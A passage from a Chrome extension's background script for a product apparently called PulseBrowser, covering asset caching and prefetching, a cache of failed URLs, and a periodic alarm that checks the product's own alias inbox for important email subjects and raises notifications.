    if (this.history.length > this.maxHistory) this.history.shift();
  },

  noteAsset(origin, assetUrl) {
    if (!origin || !assetUrl) return;

    if (!this.assets.has(origin)) {
      this.assets.set(origin, new Set());
    }

    const set = this.assets.get(origin);

    // ⭐ If we already have too many assets, remove the oldest
    if (set.size >= this.maxAssetsPerOrigin) {
      const first = set.values().next().value; // oldest entry
      set.delete(first);
    }

    set.add(assetUrl);
  },

  async warmRecentAssets(origin) {
    if (!origin || !this.assets.has(origin)) return;

    const set = this.assets.get(origin);

    for (const url of set) {
      try {
        fetch(url, { cache: "force-cache" }).catch(() => {});
        PulseRealmState.warmAssetsTriggered += 1;
      } catch (_) {}
    }

    console.log("[PBTemporalCache] Warmed recent assets for", origin, set.size);
  }
};


// Example kernel usage:
// PBTemporalCache.noteNavigation(tab.url);
// PBTemporalCache.noteAsset(origin, origin + "/main.js");
// PBTemporalCache.warmRecentAssets(origin);

// ============================================================================
//  PBGlobalAssetMap.js — Predictive asset warming (framework/CDN awareness)
// ============================================================================

const PBGlobalAssetMap = {
  commonAssetPatterns: [
    /\/main(\.[a-z0-9]+)?\.js$/,
    /\/bundle(\.[a-z0-9]+)?\.js$/,
    /\/app(\.[a-z0-9]+)?\.js$/,
    /\/styles(\.[a-z0-9]+)?\.css$/,
    /\/app(\.[a-z0-9]+)?\.css$/,
    /\/manifest\.json$/,
    /\/engine(\.[a-z0-9]+)?\.wasm$/
  ],

  commonCDNs: [
    /cdnjs\.cloudflare\.com/,
    /cdn\.jsdelivr\.net/,
    /unpkg\.com/,
    /fonts\.googleapis\.com/,
    /fonts\.gstatic\.com/
  ],

  maxAssetsPerOrigin: 20, // ⭐ limit warmed assets per origin

  async scanAndWarm(origin, resourceList = []) {
    if (!origin) return;

    // ⭐ Load permanent per-URL fail-cache
    const store = await chrome.storage.local.get(["pb_fail_cache"]);
    const fails = store.pb_fail_cache || {};

    const urlsToWarm = [];

    for (const res of resourceList) {
      if (!res || typeof res !== "string") continue;

      // ⭐ Skip permanently failed URLs
      if (fails[res] >= 2) {
        console.log("[PBGlobalAssetMap] PERMANENT SKIP (2× 404):", res);
        continue;
      }

      // ⭐ Only warm assets matching known patterns
      if (this.commonAssetPatterns.some((re) => re.test(res))) {
        urlsToWarm.push(res);
      }
    }

    // ⭐ Limit warmed assets per origin
    if (urlsToWarm.length > this.maxAssetsPerOrigin) {
      urlsToWarm.splice(0, urlsToWarm.length - this.maxAssetsPerOrigin);
    }

    let warmedCount = 0;

    // ⭐ Warm each asset
    for (const url of urlsToWarm) {
      try {
        const res = await fetch(url, { cache: "force-cache" }).catch(() => null);

        if (res && res.status === 404) {
          fails[url] = (fails[url] || 0) + 1;
          lastFailURL = url;
          console.log("[PBGlobalAssetMap] 404 for", url);

          if (fails[url] >= 2) {
            await safeStorageSet({ pb_fail_cache: fails });
          }
        } else {
          warmedCount++;
        }
      } catch (_) {}
    }

    // ⭐ Save updated fail-cache
    await safeStorageSet({ pb_fail_cache: fails });

    console.log("[PBGlobalAssetMap] Warmed predicted assets for", origin, warmedCount);
  }
};


// Example usage:
// From content script, collect <script src>, <link href>, <img src> and send to kernel.
// Kernel: PBGlobalAssetMap.scanAndWarm(origin, resourceList);

// ============================================================================
//  HEROGPU STATE CACHE & ALWAYS-ON AI EMAIL SUBJECT MONITOR (MV3 Alarm)
//  Checks @pulseworld.net alias inbox subjects every 5 min (including forwarded
//  emails from Gmail/Outlook) with 0% idle CPU, alerting once per new important
//  subject without ever reading bodies unless the user explicitly consents.
// ============================================================================
// One-time migration: older builds saved a 512 MB default. Move that legacy default to the new 2512 MB default.
// Any value the user chose after this migration is preserved.
async function migrateHeroBudgetOnce() {
  try {
    const s = await chrome.storage.local.get(["pwHeroGpuBudgetMigrated", "pwHeroGpuMaxMemoryMb"]);
    if (s?.pwHeroGpuBudgetMigrated) return;
    const patch = { pwHeroGpuBudgetMigrated: true };
    if (Number(s?.pwHeroGpuMaxMemoryMb) === 512) patch.pwHeroGpuMaxMemoryMb = 2512;
    await chrome.storage.local.set(patch);
  } catch (_) {}
}

let lastHeroGpuState = {
  sdkVersion: "0.6.1+e3bcd17",
  mergedInOffscreen: true,
  enabled: false,
  hasOperatorKey: false,
  status: "standby_no_key",
  maxMemoryBudgetMb: 2512,
};

const EMAIL_MONITOR_ALARM = "pw_email_subject_monitor";
const IMPORTANT_SUBJECT_RE = /\b(urgent|important|alert|security|verify|verification|code|otp|password|bank|stripe|invoice|payment|receipt|outage|power|belize|action required|suspended|confirm|approved|waitlist|gravity|herogpu|zerogpu|order|fiverr)\b/i;

function setupEmailMonitorAlarm(enabled = true) {
  try {
    if (!chrome.alarms) return;
    if (!enabled) {
      chrome.alarms.clear(EMAIL_MONITOR_ALARM);
      return;
    }
    chrome.alarms.create(EMAIL_MONITOR_ALARM, { delayInMinutes: 1, periodInMinutes: 5 });
  } catch (_) {}
}

async function runBackgroundEmailSubjectMonitor({ manual = false, userID = null, alias = null } = {}) {
  try {
    const store = await chrome.storage.local.get([
      "pwEmailMonitorEnabled",
      "pwEmailMonitorNotifiedIds",
      "MyPulseIdentity",
    ]);
    if (!manual && store.pwEmailMonitorEnabled === false) {
      return { ok: true, skipped: true, reason: "monitor_disabled" };
    }
    const idObj = store.MyPulseIdentity || MyPulseIdentity || {};
    const resolvedUserID = userID || idObj.userID || null;
    const resolvedLocalId = idObj.id || idObj.localId || null;
    const resolvedStripeId = idObj.stripeID || idObj.tokenID || null;
    const resolvedAlias = alias || idObj.aliasEmail || idObj.aliasHandle || (idObj.name ? String(idObj.name).replace(/-\d+$/, "").trim() : null) || null;
    if (!resolvedUserID && !resolvedLocalId && !resolvedStripeId && !resolvedAlias) {
      return { ok: true, skipped: true, reason: "no_identity_synced_yet" };
    }

    const res = await fetch("https://www.pulseworld.net/.netlify/functions/PULSE-SERVER-EMAIL", {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({
        action: "inbox",
        userID: resolvedUserID || undefined,
        localId: resolvedLocalId || undefined,
        stripeID: resolvedStripeId || undefined,
        alias: resolvedAlias || undefined,
        limit: 20,
      }),
    }).then((r) => r.json());

    if (!res?.ok) return { ok: false, error: res?.error || "Inbox check failed" };

    const inbox = Array.isArray(res.inboxSubjects) ? res.inboxSubjects : [];
    const seenList = Array.isArray(store.pwEmailMonitorNotifiedIds) ? store.pwEmailMonitorNotifiedIds : [];
    const seenSet = new Set(seenList);
    const newlyImportant = [];

    for (const item of inbox) {
      const msgKey = String(item.id || `${item.from || ""}|${item.subject || ""}|${item.receivedAt || ""}`);
      if (!msgKey || seenSet.has(msgKey)) continue;
      const isImportant = Boolean(item.important) || IMPORTANT_SUBJECT_RE.test(String(item.subject || ""));
      if (isImportant) {
        newlyImportant.push({ ...item, msgKey });
        seenSet.add(msgKey);
      }
    }

    if (newlyImportant.length > 0) {
      const updatedSeen = Array.from(seenSet).slice(-120);
      await safeStorageSet({
        pwEmailMonitorNotifiedIds: updatedSeen,
        pwEmailMonitorLastCheck: { ts: Date.now(), unreadCount: res.unreadCount || 0, importantCount: newlyImportant.length, aliasEmail: res.aliasEmail || resolvedAlias },
      });

      const top = newlyImportant[0];
      try {
        if (chrome.notifications?.create) {
          chrome.notifications.create(`pw_mail_${Date.now()}`, {
            type: "basic",
            iconUrl: "PulseWorldSplash512.png",
            title: newlyImportant.length === 1
              ? `📬 Important PulseWorld Email`
              : `📬 ${newlyImportant.length} Important PulseWorld Emails`,
            message: `${top.from || "Sender"}: ${top.subject || "(No Subject)"}`,
            priority: 1,
          });
        }
      } catch (_) {}

      try {
        chrome.runtime.sendMessage(
          {
            type: "PB_EMAIL_MONITOR_ALERT",
            aliasEmail: res.aliasEmail || resolvedAlias,
            items: newlyImportant.slice(0, 5),
            unreadCount: res.unreadCount || inbox.length,
          },
          () => { void chrome.runtime.lastError; }
        );
      } catch (_) {}
    } else {
      await safeStorageSet({
        pwEmailMonitorLastCheck: { ts: Date.now(), unreadCount: res.unreadCount || 0, importantCount: 0, aliasEmail: res.aliasEmail || resolvedAlias },
      });
    }

    return {
      ok: true,
      aliasEmail: res.aliasEmail || resolvedAlias,
      totalChecked: inbox.length,
      unreadCount: res.unreadCount || 0,
      newImportantCount: newlyImportant.length,
      items: newlyImportant,
    };
  } catch (err) {
    return { ok: false, error: err?.message || String(err) };
  }
}

try {
  if (chrome.alarms?.onAlarm) {
    chrome.alarms.onAlarm.addListener((alarm) => {
      if (alarm && alarm.name === EMAIL_MONITOR_ALARM) {
        runBackgroundEmailSubjectMonitor({ manual: false }).catch(() => {});
      }
    });
    setupEmailMonitorAlarm(true);
  }
} catch (_) {}

// ============================================================================
//  END OF KERNEL
// ============================================================================
console.log("%c[PULSEBROWSER OS KERNEL] Ultra Edition Ready (14 subsystems online)",
  "color:#00FF9C; font-weight:bold;");
